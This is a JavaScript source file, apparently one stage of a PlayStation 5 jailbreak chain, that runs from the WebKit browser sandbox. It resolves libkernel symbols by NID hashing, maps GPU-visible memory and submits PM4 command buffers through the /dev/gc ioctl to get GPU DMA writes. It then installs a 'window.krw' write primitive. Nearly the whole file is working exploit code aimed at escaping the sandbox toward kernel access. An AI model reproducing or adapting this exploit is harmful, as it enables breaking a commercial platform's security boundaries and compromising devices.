// C-GCIB kernel stage — pure-syscall lane for the WebKit context.
// PROVEN submit path (13.60 live, Dec 21 2026; 14.00/14.40 static, Pass 16):
//   GPU-visible memory via sceKernelAllocateMainDirectMemory +
//   sceKernelMapNamedDirectMemory with PROT_GPU_READ|PROT_GPU_WRITE (GPU sees
//   the same addresses — PM4 WRITE_DATA to the CPU VA works).
//   Submit: /dev/gc ioctl 0xC0108102, arg {u32 pad, u32 count(<0x1000),
//   u64 user_desc_va}; kernel copyin's count*16 bytes of descriptors:
//     desc = {0xC0023F00 (PM4 INDIRECT_BUFFER), ib_lo, ib_hi, size_dwords}
//     kernel ORs title VMID into bits 28..31 of the size dword.
// The old 0xC0848119 subcmd 0x10001 IB-redirect path is DISPROVEN (Pass 14)
// and is NOT used here.
//
// Stages:
//   0 gates    open /dev/gc from webkit sandbox
//   1 setup    resolve libkernel NIDs (data segments only, XOM-safe), alloc +
//              map cmd + target pages with GPU prot
//   2 selftest PM4 WRITE_DATA magics -> submit -> poll target
//   3 krw      window.krw.write(pa, values) — GPU write to mapped VA only.
//              Read/scan NOT available on this path (no DMA read proven).
//
// Tunables: window.GCIB_CFG = {
//   gpuProt (default 0x33), pollMs (8000), writeSettleMs (500),
//   namedMap (default true: MapNamedDirectMemory; false: MapDirectMemory)
// }

import { int64 } from "./utils/int64.js";

const GC_SUBMIT = 0xC0108102;
const PAGE = 0x4000;
const PAGE_DWORDS = PAGE / 4;
const O_RDWR = 2;
const PROT_RW = 3;
const PROT_GPU_READ = 0x10;   // TODO: verify against Sony headers
const PROT_GPU_WRITE = 0x20;  // TODO: verify against Sony headers
const PROT_ALL_GPU = PROT_GPU_READ | PROT_GPU_WRITE | PROT_RW;

// AMD PM4 Type 3 header: opcode bits 15:8, body count-1 bits 29:16.
const PM4_T3 = (op, bodyDwordsMinus1) =>
  (0xC0000000 | ((op & 0xff) << 8) | ((bodyDwordsMinus1 & 0x3fff) << 16)) >>> 0;
const NOP_HDR    = PM4_T3(0x10, 0); // + 1 pad dword = 2 dwords per NOP
const WRITE1_HDR = PM4_T3(0x37, 3); // + 4 body dwords = 5 dwords
const IB_DESC_HDR = 0xC0023F00;     // PM4 INDIRECT_BUFFER, body 2 dwords
const WR_CTRL = ((5 << 8) | (1 << 16)) >>> 0;

const MAGIC = [0xC0FFEE42, 0xDEADBEEF, 0x41545244, 0xBADC0DE5];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const NID_CHARSET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-";
const NID_SALT = [0x51, 0x8d, 0x64, 0xa6, 0x35, 0xde, 0xd8, 0xc1, 0xe6, 0xb0, 0x39, 0xb1, 0xc3, 0xe5, 0x52, 0x30];
// Computed at runtime via ps5Nid(); listed here for reference:
//   sceKernelAllocateMainDirectMemory / sceKernelMapNamedDirectMemory
const NID_ALLOC_MAIN = null; // resolved dynamically
const NID_MAP_NAMED = null;

function sha1Bytes(bytes) {
  const msg = Array.from(bytes);
  const bitLen = msg.length * 8;
  msg.push(0x80);
  while ((msg.length % 64) !== 56) msg.push(0);
  for (let i = 7; i >= 0; i--) msg.push((bitLen / Math.pow(256, i)) & 0xff);
  let h0 = 0x67452301, h1 = 0xefcdab89, h2 = 0x98badcfe, h3 = 0x10325476, h4 = 0xc3d2e1f0;
  const rol = (x, n) => ((x << n) | (x >>> (32 - n))) >>> 0;
  for (let off = 0; off < msg.length; off += 64) {
    const w = new Uint32Array(80);
    for (let i = 0; i < 16; i++) {
      w[i] = ((msg[off + i * 4] << 24) | (msg[off + i * 4 + 1] << 16) |
              (msg[off + i * 4 + 2] << 8) | msg[off + i * 4 + 3]) >>> 0;
    }
    for (let i = 16; i < 80; i++) w[i] = rol(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    let a = h0, b = h1, c = h2, d = h3, e = h4;
    for (let i = 0; i < 80; i++) {
      let f, k;
      if (i < 20) { f = (b & c) | (~b & d); k = 0x5a827999; }
      else if (i < 40) { f = b ^ c ^ d; k = 0x6ed9eba1; }
      else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8f1bbcdc; }
      else { f = b ^ c ^ d; k = 0xca62c1d6; }
      const t = (rol(a, 5) + f + e + k + w[i]) >>> 0;
      e = d; d = c; c = rol(b, 30); b = a; a = t;
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0; h4 = (h4 + e) >>> 0;
  }
  const out = new Uint8Array(20);
  [h0, h1, h2, h3, h4].forEach((h, i) => {
    out[i * 4] = h >>> 24; out[i * 4 + 1] = h >>> 16; out[i * 4 + 2] = h >>> 8; out[i * 4 + 3] = h;
  });
  return out;
}

function ps5Nid(name) {
  const bytes = [];
  for (let i = 0; i < name.length; i++) bytes.push(name.charCodeAt(i) & 0xff);
  const digest = sha1Bytes(bytes.concat(NID_SALT));
  let s = "";
  for (let i = 0; i < 9; i += 3) {
    const v = (digest[7 - i] << 16) | (digest[7 - i - 1] << 8) | digest[7 - i - 2];
    s += NID_CHARSET[(v >>> 18) & 63] + NID_CHARSET[(v >>> 12) & 63] +
         NID_CHARSET[(v >>> 6) & 63] + NID_CHARSET[v & 63];
  }
  return s.slice(0, 11);
}

function cfg() {
  const c = window.GCIB_CFG || {};
  return {
    gpuProt: c.gpuProt ?? PROT_ALL_GPU,
    pollMs: c.pollMs ?? 8000,
    writeSettleMs: c.writeSettleMs ?? 500,
    namedMap: c.namedMap ?? true,
  };
}

export async function runKernelExploit(p, chain, log) {
  const paint = () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
  const say = async (m, t) => { log("[gcib] " + m, t || "log"); await paint(); };
  await say("gcib enter fw=" + (window.fw_str || "?"));
  const C = cfg();

  const sys = async (nr, ...a) => (await chain.syscall(nr, ...a)).low | 0;
  const hex = (v) => {
    if (v && v.low !== undefined) {
      return "0x" + (v.hi >>> 0).toString(16).padStart(8, "0") + (v.low >>> 0).toString(16).padStart(8, "0");
    }
    return "0x" + Number(v).toString(16);
  };
  const toI64 = (v) => {
    if (v instanceof int64 || (v && typeof v === "object" && "low" in v)) return new int64(v.low, v.hi || 0);
    return new int64(Number(v) >>> 0, Math.floor(Number(v) / 0x100000000) >>> 0);
  };

  // ---------- Stage 0 ----------
  await say("stage0: opening /dev/gc (fw=" + (window.fw_str || "?") + ")");
  const gfd = await sys(SYS_OPEN, p.stringify("/dev/gc"), O_RDWR, 0);
  await say("/dev/gc fd=" + gfd + (gfd < 0 ? " errno=" + (-gfd) : ""), gfd < 0 ? "error" : "info");
  if (gfd < 0) throw new Error("gc unreachable from webkit");

  // ---------- Stage 1: NID resolve + alloc/map ----------
  const isBadVa = (va) => !va || (va.hi >>> 0) >= 0x8000 ||
    (va.hi === 0 && (va.low >>> 0) < 0x10000);

  const resolveLkSymbols = async () => {
    const out = { allocMain: null, mapNamed: null, mapDirect: null, error: null };
    const base = p.libKernelBase;
    const RO_MIN = 0x48000, RO_MAX = 0x100000;
    const inRo = (off, len) => off >= RO_MIN && len >= 0 && off + len <= RO_MAX;
    const relOff = (v) => {
      if (!v || v.hi === 0) {
        const o = v ? v.low >>> 0 : -1;
        if (inRo(o, 1)) return o;
      }
      if (v) {
        const borrow = (v.low >>> 0) < (base.low >>> 0) ? 1 : 0;
        if (((v.hi - base.hi - borrow) >>> 0) === 0) {
          const o = (v.low - base.low) >>> 0;
          if (inRo(o, 1)) return o;
        }
      }
      return -1;
    };
    const readStr = (off, maxLen) => {
      let s = "";
      for (let i = 0; i < maxLen && inRo(off + i, 1); i++) {
        const c = p.read1(base.add32(off + i));
        if (!c) break;
        s += String.fromCharCode(c);
      }
      return s;
    };

    const nids = {
      [ps5Nid("sceKernelAllocateMainDirectMemory")]: "allocMain",
      [ps5Nid("sceKernelMapNamedDirectMemory")]: "mapNamed",
      [ps5Nid("sceKernelMapDirectMemory")]: "mapDirect",
      [ps5Nid("__error")]: "error",
    };
    await say("NIDs: allocMain=" + ps5Nid("sceKernelAllocateMainDirectMemory") +
        " mapNamed=" + ps5Nid("sceKernelMapNamedDirectMemory"));
    let strOff = -1, strSz = 0, symOff = -1, dynOff = -1, nchain = 4096;
    for (const [scanLo, scanHi] of [[0x68000, 0x78000], [0x78000, 0x90000], [0x48000, 0x68000]]) {
      for (let off = scanLo; off < scanHi - 16 && dynOff < 0; off += 8) {
        const t0 = p.read8(base.add32(off));
        if (t0.hi !== 0 || t0.low !== 5) continue; // DT_STRTAB anchor
        let sOff = relOff(p.read8(base.add32(off + 8))), syOff = -1, sz = 0, nc = 0, terminated = false;
        for (let j = -64; j <= 64; j++) {
          const eOff = off + j * 16;
          if (!inRo(eOff, 16)) break;
          const tag = p.read8(base.add32(eOff)), val = p.read8(base.add32(eOff + 8));
          if (tag.hi === 0 && tag.low === 0) {
            if (j > 0) { terminated = true; break; }
            continue;
          }
          if (tag.hi !== 0) continue;
          if (tag.low === 6) syOff = relOff(val);
          else if (tag.low === 10 && val.hi === 0) sz = val.low >>> 0;
          else if (tag.low === 4) {
            const hOff = relOff(val);
            if (inRo(hOff, 8)) nc = Math.min(p.read4(base.add32(hOff + 4)) >>> 0, 4096);
          }
        }
        if (terminated && sz >= 0x100 && sz <= 0x80000 && inRo(sOff, sz) && inRo(syOff, 24)) {
          dynOff = off; strOff = sOff; symOff = syOff; strSz = sz;
          if (nc > 0) nchain = nc;
        }
      }
      if (dynOff >= 0) break;
    }
    if (dynOff < 0) {
      await say("PT_DYNAMIC not found in RW/R data window");
      return out;
    }
    await say("PT_DYNAMIC @ +" + dynOff.toString(16) + " strtab=+" + strOff.toString(16) + " sz=0x" + strSz.toString(16) + " nchain=" + nchain);

    const wantOffs = {};
    for (let off = 0; off + 12 <= strSz; off++) {
      if (p.read1(base.add32(strOff + off + 11)) !== 0x23) continue; // '#'
      const id = readStr(strOff + off, 11);
      if (nids[id]) {
        wantOffs[off] = nids[id];
        await say("found NID " + id + " (" + nids[id] + ") @ strtab+" + off);
      }
      off += 10;
    }
    if (!Object.keys(wantOffs).length) return out;

    for (let i = 0; i < nchain && Object.keys(wantOffs).length > 0; i++) {
      const so = symOff + i * 24;
      if (!inRo(so, 24)) break;
      const stName = p.read4(base.add32(so)) >>> 0;
      if (wantOffs[stName] === undefined) continue;
      const stVal = p.read8(base.add32(so + 8));
      const sv = stVal.low >>> 0;
      if (stVal.hi !== 0 || sv < 0x1000 || sv >= RO_MIN) continue; // code VA: jumped to, never read
      out[wantOffs[stName]] = base.add32(sv);
      delete wantOffs[stName];
    }
    return out;
  };

  await say("resolving libkernel NIDs via data segments (no XOM reads)...");
  const syms = await resolveLkSymbols();
  await say("allocMain=" + (syms.allocMain ? hex(syms.allocMain) : "null") +
      " mapNamed=" + (syms.mapNamed ? hex(syms.mapNamed) : "null") +
      " mapDirect=" + (syms.mapDirect ? hex(syms.mapDirect) : "null"));

  const mapFn = C.namedMap ? (syms.mapNamed || syms.mapDirect) : syms.mapDirect;
  if (!syms.allocMain || !mapFn)
    throw new Error("required libkernel symbols unresolved (allocMain/map)");

  // sceKernelAllocateMainDirectMemory(void** start, len, align, prot, name, flags)
  // sceKernelMapNamedDirectMemory(void** addr, len, prot, flags, pa, align, name)
  const nameBuf = p.stringify("gcib");
  const allocMap = async (label) => {
    const outPa = p.malloc(0x10, 1);
    p.write8(outPa, new int64(0, 0));
    const rcA = await chain.call(syms.allocMain, outPa, PAGE, PAGE, C.gpuProt, nameBuf, 0);
    const pa = p.read8(outPa);
    await say(label + " allocMain rc=" + hex(rcA) + " pa=" + hex(pa));
    if ((rcA.low | 0) < 0 || isBadVa(pa)) return new int64(0xffffffff, 0xffffffff);
    const outVa = p.malloc(0x10, 1);
    p.write8(outVa, new int64(0, 0));
    let rcM;
    if (C.namedMap && syms.mapNamed)
      rcM = await chain.call(syms.mapNamed, outVa, PAGE, C.gpuProt, 0, pa, PAGE, nameBuf);
    else
      rcM = await chain.call(mapFn, outVa, PAGE, C.gpuProt, 0, pa, PAGE);
    const va = p.read8(outVa);
    await say(label + " map rc=" + hex(rcM) + " va=" + hex(va));
    if ((rcM.low >>> 0) !== 0 || (rcM.hi >>> 0) !== 0 || isBadVa(va))
      return new int64(0xffffffff, 0xffffffff);
    return va;
  };

  await say("stage1: alloc + map cmd/tgt with GPU prot=0x" + C.gpuProt.toString(16));
  const vaCmd = await allocMap("cmd");
  const vaTgt = await allocMap("tgt");
  say("vaCmd=" + hex(vaCmd) + " vaTgt=" + hex(vaTgt));
  if (isBadVa(vaCmd) || isBadVa(vaTgt))
    throw new Error("alloc/map failed");

  for (let i = 0; i < PAGE_DWORDS; i += 2) {
    p.write4(vaCmd.add32(i * 4), NOP_HDR);
    p.write4(vaCmd.add32((i + 1) * 4), 0);
  }
  for (let i = 0; i < 16; i++) p.write4(vaTgt.add32(i * 4), 0xAAAAAAAA);

  // ---------- helpers ----------
  const finishIb = (d, targetLen = 64) => {
    while (d.length + 2 <= targetLen) d.push(NOP_HDR, 0);
    return d;
  };
  const buildWritePackets = (dstBase, values) => {
    const base = toI64(dstBase);
    const d = [];
    for (let i = 0; i < values.length; i++) {
      const dst = base.add32(i * 4);
      d.push(WRITE1_HDR, WR_CTRL, dst.low >>> 0, dst.hi >>> 0, values[i] >>> 0);
    }
    return finishIb(d);
  };
  const loadBuf = (d) => {
    for (let i = 0; i < d.length; i++) p.write4(vaCmd.add32(i * 4), d[i] >>> 0);
  };

  // descriptor lives in user heap (kernel copyin's it); VA inside descriptor
  // is the GPU address of the PM4 buffer (= mapped CPU VA, proven same space).
  const submitIb = async (ibVa, nDwords) => {
    const desc = p.malloc(0x10, 1);
    p.write4(desc.add32(0), IB_DESC_HDR);
    p.write4(desc.add32(4), ibVa.low >>> 0);
    p.write4(desc.add32(8), ibVa.hi >>> 0);
    p.write4(desc.add32(12), nDwords >>> 0); // vmid bits filled by kernel
    const req = p.malloc(0x10, 1);
    p.write4(req.add32(0), 0);
    p.write4(req.add32(4), 1); // count
    p.write8(req.add32(8), desc);
    return await sys(SYS_IOCTL, gfd, GC_SUBMIT, req);
  };

  const gpuWriteVa = async (dst, values) => {
    const wb = buildWritePackets(dst, values);
    loadBuf(wb);
    const r = await submitIb(vaCmd, wb.length);
    await sleep(C.writeSettleMs);
    return r;
  };

  // ---------- Stage 2: WRITE_DATA self-test (VA dst, proven) ----------
  say("stage2: WRITE_DATA test dst=" + hex(vaTgt) + " (VA)");
  const r0 = await gpuWriteVa(vaTgt, MAGIC);
  say("submit ret=" + r0, r0 === 0 ? "info" : "error");
  const t0 = Date.now();
  while (Date.now() - t0 < C.pollMs) {
    if ((p.read4(vaTgt) >>> 0) === MAGIC[0]) break;
    await sleep(100);
  }
  const got = [];
  for (let i = 0; i < 4; i++) got.push(p.read4(vaTgt.add32(i * 4)) >>> 0);
  say("target[0..3]=" + got.map((x) => x.toString(16)));
  const dmaWriteOk = got.every((v, i) => v === MAGIC[i]);
  if (dmaWriteOk) say("*** GPU DMA WRITE CONFIRMED FROM WEBKIT ***", "success");
  else say("no write — check gpuProt / GCIB_CFG", "error");

  // ---------- Stage 3: krw (write-only on this path) ----------
  const krw = {
    // Writes only to GPU-mapped VAs (alloc'd via this stage). Arbitrary
    // PA/kernel VA write is NOT proven from WebKit: GPU VA == CPU VA holds
    // only inside the direct-mapped allocation.
    write: async (va, values) => {
      const arr = Array.from(values).map((v) => v >>> 0);
      for (let off = 0; off < arr.length; off += 800) {
        const r = await gpuWriteVa(toI64(va).add32(off * 4), arr.slice(off, off + 800));
        if (r !== 0) return r;
      }
      return 0;
    },
  };
  window.krw = krw;
  say("window.krw installed (write only — no GPU read path proven)", "info");

  say("done. Tunables: window.GCIB_CFG = {gpuProt, pollMs, writeSettleMs, namedMap} then reload");
  return { done: true, dmaWrite: dmaWriteOk };
}
